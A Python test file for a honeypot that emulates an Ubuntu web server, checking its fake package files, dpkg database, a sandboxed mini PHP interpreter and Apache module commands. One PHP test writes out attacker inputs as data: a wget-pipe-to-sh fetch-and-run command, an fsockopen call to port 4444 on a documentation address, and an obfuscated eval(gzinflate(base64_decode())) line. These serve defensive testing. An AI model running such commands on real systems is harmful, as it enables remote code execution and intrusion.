"""The packages of the decoy's services, as a real installation leaves them
(honeypot/core/package_files.py)."""

import hashlib
import json
import shlex
from pathlib import Path

import pytest

from honeypot.core import mini_php, mini_python, package_files, program_texts
from honeypot.core.commands import CommandEmulator
from honeypot.core.identity import _derive, get_identity
from honeypot.core.identity import _store as identity_store
from honeypot.core.mini_python import Host
from honeypot.core.shell_state import ShellState, shell_states
from honeypot.core.streams import plain
from honeypot.core.vfs import VirtualFS, get_vfs
from honeypot.tests.test_webroot import _get, shell, site  # noqa: F401 - fixtures
from honeypot.tests.test_http_fingerprint import APACHE, decoy  # noqa: F401 - fixture
from honeypot.tests.test_shell_hardening import _deployment, run  # noqa: F401 - fixture
from tools.real_attacks import php_answers

AUDIT = Path(__file__).resolve().parents[2] / "docs/evaluation/fingerprint/2-after-fixes/http-apache-focal.json"


def ask(line, state=None, is_root=True):
    text, status = CommandEmulator(get_identity(), terminal=False).run(
        line.split(), state or ShellState(), "root" if is_root else "admin", is_root, None)
    return plain(text), status


@pytest.fixture(scope="module")
def nginx_host():
    return VirtualFS(_derive(75))


@pytest.fixture(scope="module")
def apache_host():
    return VirtualFS(_derive(8))


class TestDisk:
    def test_nginx_is_set_up_as_its_packages_do(self, nginx_host):
        nodes = nginx_host.nodes
        assert {"fastcgi.conf", "mime.types", "koi-utf", "modules-available", "snippets", "win-utf"} <= nginx_host.children["/etc/nginx"]
        assert nodes["/etc/nginx/modules-enabled/50-mod-stream.conf"].target == "/usr/share/nginx/modules-available/mod-stream.conf"
        assert b"include /etc/nginx/sites-enabled/*;" in nodes["/etc/nginx/nginx.conf"].content
        assert "/etc/apache2/apache2.conf" not in nodes

    def test_apache_loads_what_its_site_needs(self, apache_host):
        enabled = apache_host.children["/etc/apache2/mods-enabled"]
        assert {"mpm_event.load", "alias.conf", "rewrite.load", "proxy.load", "proxy_http.load"} <= enabled
        assert all(f"/etc/apache2/mods-available/{name}" in apache_host.nodes for name in enabled)
        assert "/etc/nginx" not in apache_host.nodes

    def test_the_ftp_server_is_configured_as_the_decoy_behaves(self, nginx_host, apache_host):
        vsftpd = apache_host.nodes["/etc/vsftpd.conf"].content.decode().splitlines()
        assert {"anonymous_enable=YES", "write_enable=YES", "anon_upload_enable=YES", "local_root=/srv/ftp", "listen=NO"} <= set(vsftpd)
        assert "anonymous_enable=NO" not in vsftpd
        proftpd = nginx_host.nodes["/etc/proftpd/proftpd.conf"].content.decode()
        assert "\nDefaultRoot\t\t\t/srv/ftp\n" in proftpd and "\nRootLogin\t\t\ton\n" in proftpd

    def test_the_database_has_its_files(self, nginx_host):
        directory = nginx_host.children["/var/lib/mysql"]
        assert {"ibdata1", "mysql.ibd", "undo_001", "#innodb_redo", "auto.cnf", "performance_schema"} <= directory
        assert nginx_host.nodes["/var/lib/mysql/ibdata1"].owner == "mysql"
        from honeypot.core.honeytokens import get_honeytokens

        name = get_honeytokens().db_name
        assert get_vfs().nodes[f"/var/lib/mysql/{name}"].mode == 0o750
        assert "users.ibd" in get_vfs().children[f"/var/lib/mysql/{name}"]

    def test_no_key_made_while_recording_is_published(self):
        for part in package_files.recorded_sets(frozenset(package_files._SHOWN_BY.values())).values():
            for path, row in part["files"].items():
                if path.endswith((".pem", ".key", "auto.cnf", "debian.cnf")):
                    assert len(row) == 6, path


class TestPackageDatabase:
    def test_files_and_owners_agree(self):
        for package in ("cron", "mysql-server-8.0"):
            files = ask(f"dpkg -L {package}")[0].splitlines()
            assert files[0] == "/." and len(files) > 20
        assert ask("dpkg -S /etc/crontab") == ("cron: /etc/crontab\n", 0)
        assert ask("dpkg -S /usr/sbin/mysqld") == ("mysql-server-core-8.0: /usr/sbin/mysqld\n", 0)
        said, status = ask("dpkg -S /nope")
        assert "no path found matching pattern /nope" in said and status == 1
        assert "coreutils: /bin/ls\n" in ask("dpkg -S */bin/ls")[0]

    def test_the_directory_of_the_database_is_full(self):
        nodes, names = get_vfs().nodes, get_vfs().children["/var/lib/dpkg/info"]
        assert len(names) > 2500 and {"bash.list", "bash.md5sums", "cron.postinst"} <= names
        for name in ("cron.list", "cron.md5sums", "cron.postinst"):
            node = nodes[f"/var/lib/dpkg/info/{name}"]
            assert len(node.content() if callable(node.content) else node.content) == node.size

    def test_sums_are_those_of_the_files_here(self):
        sums = dict(reversed(line.split("  ", 1)) for line in ask("cat /var/lib/dpkg/info/cron.md5sums")[0].splitlines())
        for path in ("usr/sbin/cron", "usr/bin/crontab"):
            assert ask(f"md5sum /{path}")[0].split()[0] == sums[path]
        assert hashlib.md5(get_vfs().nodes["/usr/sbin/cron"].content()).hexdigest() == sums["usr/sbin/cron"]

    def test_versions_are_the_ones_the_package_index_offers(self):
        from honeypot.core import mini_mysql

        listed = {row.split()[1]: row.split()[2] for row in ask("dpkg -l")[0].splitlines()[5:]}
        assert listed["mysql-server"] == listed["mysql-client-core-8.0"] == mini_mysql.VERSION
        assert mini_mysql.VERSION.partition("-")[0] in program_texts.recorded("mysqld", "--version")[0]

    def test_the_installation_is_in_the_logs(self):
        history = get_vfs().nodes["/var/log/apt/history.log"].content.decode()
        assert "Commandline: apt install " in history and "mysql-server:amd64 (" in history
        assert " status installed mysql-server-core-8.0:amd64 " in get_vfs().nodes["/var/log/dpkg.log"].content.decode()


class TestPhp:
    """``php`` on the hosts that have it. Nothing of it is run."""

    @staticmethod
    def php(code, journal=None, whole=False, files=None):
        files = {} if files is None else files

        def write(path, data, append):
            files[path] = (files.get(path, b"") if append else b"") + data
            return ""

        host = Host(user="root", uid=0, home="/root", cwd="/root", pid=4242, environment={"HOME": "/root"}, hostname="web-01", release="5.4.0-150-generic",
                    version="#167-Ubuntu SMP", cores=2, read=lambda path: files.get(path, "ENOENT"), kind=lambda path: "file" if path in files else "",
                    listdir=lambda path: [], write=write, program=lambda name: True)
        program = mini_php.Php(host, journal if journal is not None else [], filename="/tmp/x.php" if whole else "Command line code")
        outcome = program.run_file(code) if whole else program.run(code)
        return plain(outcome.text), outcome.status

    @pytest.mark.parametrize("code, wanted", [
        ('echo 1+2*3, "\\n";', "7\n"),
        ('$a = "x"; echo "v=$a {$a}s", \'$a\';', "v=x xs$a"),
        ("$a = [1, 'k' => [2, 3]]; echo $a['k'][1], count($a);", "32"),
        ("$n = 0; while (true) { $n++; if ($n == 2) continue; if ($n > 4) break; echo $n; }", "134"),
        ("foreach (explode(',', 'a,b') as $i => $v) echo $i, $v;", "0a1b"),
        ("echo 7/2, ' ', 6/2, ' ', 7%3, ' ', 2**10, ' ', 1 == '1' ? 'y' : 'n';", "3.5 3 1 1024 y"),
        ("eval(gzinflate(base64_decode('S03OyFdQSs1LLFKyBgA=')));", "end"),
        ("echo strrev('abc') . str_rot13('nop') . strtoupper('q') . substr('hello', 1, -1);", "cbaabcQell"),
        ("var_dump(null, false, 'a', 1.5);", 'NULL\nbool(false)\nstring(1) "a"\nfloat(1.5)\n'),
        ("@file_get_contents('/nope'); echo 'ok';", "ok"),
    ])
    def test_expressions(self, code, wanted):
        if "gzinflate" in code:
            import base64
            import zlib

            code = f"eval(gzinflate(base64_decode('{base64.b64encode(zlib.compress(b'echo chr(101).chr(110).chr(100);')[2:-4]).decode()}')));"
        assert self.php(code) == (wanted, 0)

    def test_a_script_prints_what_is_outside_its_tags(self):
        assert self.php("<b><?= 6*7 ?></b>\n<?php if (1) { echo 'x'; } ?>\nend\n", whole=True) == ("<b>42</b>\nxend\n", 0)

    def test_what_it_asks_of_the_machine_is_asked(self):
        with pytest.raises(mini_python.Needs) as need:
            self.php("$out = shell_exec('wget -O- http://203.0.113.4/x | sh');")
        assert need.value.kind == "command" and need.value.what[0] == "wget -O- http://203.0.113.4/x | sh"
        with pytest.raises(mini_python.Needs) as need:
            self.php('$s = fsockopen("tcp://203.0.113.4", 4444);')
        assert need.value.what[:2] == ("203.0.113.4", 4444)
        files = {}
        self.php("file_put_contents('a.php', '<?php evil();');", files=files)
        assert files == {"/root/a.php": b"<?php evil();"}

    def test_mistakes_are_reported_as_php_does(self):
        assert self.php("echo 1") == (
            "PHP Parse error:  syntax error, unexpected end of file, expecting ';' or ',' in Command line code on line 1\n", 254)
        said, status = self.php("nope();")
        assert "Call to undefined function nope()" in said and status == 255
        with pytest.raises(mini_python.Unknown):
            self.php("preg_match('/a/', 'b');")
        assert "undefined function curl_init()" in self.php("curl_init('x');")[0]  # its extension is another package

    @pytest.mark.parametrize("code", [
        "while (1) {}", "$a = 'x'; while (1) $a .= $a;", "echo str_repeat('a', 1 << 40);", "$a = []; while (1) $a[] = 1;", "echo 2 ** 99999999;",
        "echo gzuncompress(gzcompress('a'));", "((((" * 200, "$a" * 5000, "echo '" + "\\'" * 20000,
    ])
    def test_it_ends(self, code):
        import time

        started = time.perf_counter()
        try:
            self.php(code)
        except mini_python.Unknown:
            pass
        assert time.perf_counter() - started < 1.5


class TestPhpAgainstTheRealOne:
    """``cases/php``: what PHP 7.4 printed for each program, and what is printed here."""

    ANSWERS = json.loads((php_answers.CASES / "answers.json").read_text(encoding="utf-8"))

    @pytest.fixture
    def php_host(self, monkeypatch):
        identity = _derive(2)
        assert "php" in str(vars(identity)).lower()
        monkeypatch.setattr(identity_store, "get", lambda: identity)

    @pytest.mark.parametrize("code", php_answers.programs(), ids=range(len(php_answers.programs())))
    async def test_answers(self, code, php_host, shell):
        status, text = self.ANSWERS[code]
        if php_answers.is_file(code):
            await run(shell, "true")
            shell_states.get(shell).write_content("/tmp/t.php", code.encode(), False, "echo")
            line = "php /tmp/t.php 2>&1"
        else:
            line = "php -r " + shlex.quote(code) + " 2>&1"
        said, ended = await run(shell, line)
        assert (plain(said), ended["exit_status"]) == (text, status)


class TestApache:
    @pytest.mark.parametrize("site", [APACHE], indirect=True, ids=["apache"])  # noqa: F811
    async def test_the_front_page_is_the_packaged_one(self, site):  # noqa: F811
        real = next(row for row in json.loads(AUDIT.read_text())["checks"] if row["id"] == "http.get_root.body")["reference"]["value"]
        status, _headers, body = await _get(site, "/")
        assert status == 200 and len(body) == real["length"] == 10918
        assert hashlib.sha256(body).hexdigest() == real["sha256"]

    @pytest.mark.parametrize("site", [APACHE], indirect=True, ids=["apache"])  # noqa: F811
    async def test_icons_are_served_and_their_directory_is_not(self, site):  # noqa: F811
        status, headers, body = await _get(site, "/icons/ubuntu-logo.png")
        assert status == 200 and body.startswith(b"\x89PNG") and len(body) == 3338
        assert headers["content-type"] == "image/png"
        assert headers["last-modified"].startswith("Wed, 02 Apr 2025")
        assert (await _get(site, "/icons/"))[0] == 403
        assert (await _get(site, "/icons/nope.gif"))[0] == 404
        assert (await _get(site, "/server-status"))[0] == 403

    @pytest.mark.parametrize("site", [APACHE], indirect=True, ids=["apache"])  # noqa: F811
    async def test_modules_are_switched_as_the_script_does(self, site, shell):  # noqa: F811
        async def said(line):
            return (await run(shell, line))[0]

        assert await said("a2enmod rewrite") == "Module rewrite already enabled\n"
        assert await said("a2enmod nope") == "ERROR: Module nope does not exist!\n"
        out = await said("a2enmod ssl")
        assert out.startswith("Considering dependency setenvif for ssl:\nModule setenvif already enabled\n")
        assert "Enabling module socache_shmcb.\nEnabling module ssl.\n" in out
        assert out.endswith("To activate the new configuration, you need to run:\n  systemctl restart apache2\n")
        assert " ssl_module (shared)\n" in await said("apache2ctl -M")
        assert "depend on proxy and need to be disabled first: proxy_http" in await said("a2dismod proxy")
        assert await said("a2dismod ssl") == "Module ssl disabled.\nTo activate the new configuration, you need to run:\n  systemctl restart apache2\n"
        assert "ssl_module" not in await said("apache2ctl -M")
        assert "Site 000-default disabled." in await said("a2dissite 000-default")
